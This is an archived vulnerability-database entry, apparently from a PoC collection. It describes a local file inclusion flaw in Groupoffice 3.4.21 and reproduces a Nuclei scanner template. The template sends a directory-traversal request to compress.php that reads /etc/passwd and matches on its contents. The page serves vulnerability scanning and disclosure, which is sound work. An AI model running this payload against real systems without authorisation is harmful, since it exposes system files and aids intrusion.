---
title: 'groupoffice-lfi: Groupoffice 3.4.21 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Groupoffice
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/groupoffice-lfi.yaml
biupoc_url: https://poc.biu.life/ti/NOopDV5YlSfZTiHxWmWDIqPSH6ZRom_k39TSQVDpnHl-BP4MyGPFBS9X0bkQEfHkDgQht-Xb50vZyJVmr6Rwe1LpJ3wsBiLeAoM
references:
- https://github.com/projectdiscovery/nuclei-templates
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://github.com/Esonhugh/Nuclei-Template-Backup/blob/Backup/TEMPLATES-STATS.md
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
---

# groupoffice-lfi: Groupoffice 3.4.21 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/NOopDV5YlSfZTiHxWmWDIqPSH6ZRom_k39TSQVDpnHl-BP4MyGPFBS9X0bkQEfHkDgQht-Xb50vZyJVmr6Rwe1LpJ3wsBiLeAoM) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Groupoffice
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Groupoffice 3.4.21 is vulnerable to local file inclusion.

## PoC

```yaml
id: groupoffice-lfi

info:
  name: Groupoffice 3.4.21 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: Groupoffice 3.4.21 is vulnerable to local file inclusion.
  reference:
    - https://cxsecurity.com/issue/WLB-2018020249
    - http://www.group-office.com
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: groupoffice,lfi,traversal,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/compress.php?file=../../../../../../../etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100e7c2b1398046a72998cc16c601dd9ecde25035779d15cb45d5835e9df0c783de022100838f5fa3908410b8d3bce8d0e7c3de9d25871220c88452b3935df3f40b87f0a8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_groupoffice-lfi-groupoffice-3-4-21-local-file-inclusion.yaml`](../../pocs/2025/2025_groupoffice-lfi-groupoffice-3-4-21-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/groupoffice-lfi.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://github.com/Esonhugh/Nuclei-Template-Backup/blob/Backup/TEMPLATES-STATS.md
- https://github.com/projectdiscovery/nuclei-templates/blob/main/TEMPLATES-STATS.json
